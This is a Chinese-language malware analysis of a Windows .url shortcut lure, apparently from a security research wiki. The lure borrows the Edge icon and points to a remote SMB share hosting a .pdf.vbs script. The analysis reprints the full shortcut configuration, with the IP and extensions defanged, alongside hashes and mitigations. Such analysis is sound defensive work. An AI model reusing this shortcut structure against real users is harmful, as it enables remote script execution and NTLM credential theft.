# [sample] Windows_202606_SMB_UNC_URLShortcut_RawIP_MsEdgeIcon_7dd48c0b（2026-06-05 采购清单快捷方式 List of Required items and services.url：Edge 图标伪装与裸 IP SMB 远程脚本投递实样）

* **攻击类型**：其他用户行为诱骗 · 快捷方式图标伪装与裸 IP SMB/UNC 远程双扩展名脚本执行（Initial Access / Execution / Credential Access）
* **活跃时间与地区**：2026-06-05 首次捕获（MalwareBazaar 归档，标签 `url`） · 面向 Windows 桌面及企业域内网终端；具体受害地区、感染规模与涉案金额未披露
* **涉事软件与样本**：原始交付文件名 `List of Required items and services.url`（Windows `InternetShortcut` 纯文本，体积 `263` 字节） · 归档家族标签 `SMB-UNC-URL-Dropper` · 本地图标伪装：`C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`（`IconIndex=11`） · 远端 SMB 共享及双扩展名脚本（已去活）：`file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services[.]pdf[.]vbs` · 样本 SHA-256：`7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2`（加密归档 ZIP SHA-256：`e2d1205e9b8a120dc1c0f0b876773aa158893db060023da2f1d214ef270dfe05`，体积 `493` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SMB-UNC-URL-Dropper_7dd48c0b0d88_7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SMB-UNC-URL-Dropper_7dd48c0b0d885936.url`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：采购需求清单快捷方式投递与本地 Edge PDF 图标伪装

* **行为序列与强迫交互**：
  1. 攻击者以采购业务主题命名投递仅 `263` 字节的 `List of Required items and services.url`（原档案提及通过 ZIP 压缩包分发）。
  2. 文件将 `IconFile` 设为本地合法浏览器 `msedge[.]exe` 并指定 `IconIndex=11`，在默认使用 Edge 打开 PDF 的系统界面中呈现与常规 PDF 文档一致的图标外观，同时借助 Windows 默认隐藏 `.url` 扩展名的机制弱化可执行风险感知。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.url` 实体为纯文本快捷方式配置，不含界面弹窗或假密码框控件）。

#### 阶段 2：用户双击解析裸 IP SMB/UNC 路径与潜在 NTLM 凭据暴露

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，Windows 资源管理器解析 `URL=file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services[.]pdf[.]vbs`，向境外裸 IP `77[.]110[.]114[.]50` 发起出站 SMB 共享连接。
  2. 注：快捷方式图标加载指向本地 `msedge[.]exe` 不会触发外连，但实际解析远程 UNC 路径建立 SMB 会话时，系统可能自动协商认证并存在向远端泄露当前用户 Net-NTLMv2 凭据哈希的风险（静态单包未观测到实际认证交互时序）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：远程拉取双扩展名 VBS 脚本执行与静态边界

* **行为序列与强迫交互**：
  1. 远程共享目录中的目标脚本采用 `.pdf.vbs` 双扩展名伪装，SMB 访问连通后系统将调用 `wscript.exe` 直接解释执行该远程 VBS 载荷。
  2. 静态边界说明：本地归档仅包含 `263` 字节 `.url` 配置文本，远端 `.pdf.vbs` 脚本主体及下游远控或凭据窃取行为未随单包落盘。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **InternetShortcut 裸 IP SMB 路径与本地 Edge 图标伪装实体（已去活，提取自本地实样 `7dd48c0b...url`）**：
  * 全文共 `7` 行非空配置文本（`263` 字节），借助系统标准快捷方式 CLSID `{000214A0-0000-0000-C000-000000000046}` 与本地 `IconIndex=11` 完成外观伪装与远端 UNC 跳转：
```ini
[InternetShortcut]
URL=file:///\\77[.]110[.]114[.]50\Downloads\List of Required items and services[.]pdf[.]vbs

IconIndex=11
HotKey=0
IDList=
IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe
[{000214A0-0000-0000-C000-000000000046}]
Prop3=19,9
```
* **混淆对抗架构与防御缓解**：
  * **架构原理（初始访问 / 执行 / 凭据访问）**：本体不携带恶意二进制而仅充当 263 字节远程路径指针，结合本地 Edge PDF 图标掩护诱导点击，同步利用出站 SMB 请求完成载荷投递与潜在 NTLM 认证触发。
  * **防御缓解措施**：在企业边界防火墙封禁出站 TCP/445（SMB）流量并禁用向非信任公网 IP 的 NTLM 自动认证；邮件网关及终端对指向 `file://` UNC 共享、公网裸 IP 或双扩展名脚本（如 `.pdf.vbs`）的 `.url` 快捷方式实施静态拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2/](https://bazaar.abuse.ch/sample/7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2/)
  * **完整 SHA-256**：`7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2`（`263` 字节；加密归档 ZIP SHA-256：`e2d1205e9b8a120dc1c0f0b876773aa158893db060023da2f1d214ef270dfe05`，体积 `493` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SMB-UNC-URL-Dropper_7dd48c0b0d88_7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SMB-UNC-URL-Dropper_7dd48c0b0d885936.url`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7dd48c0b0d885936\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.url`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\7dd48c0b0d885936ae1b45e7f08b3304c17a51d422b8e6d0a5253e4433736ce2.zip`
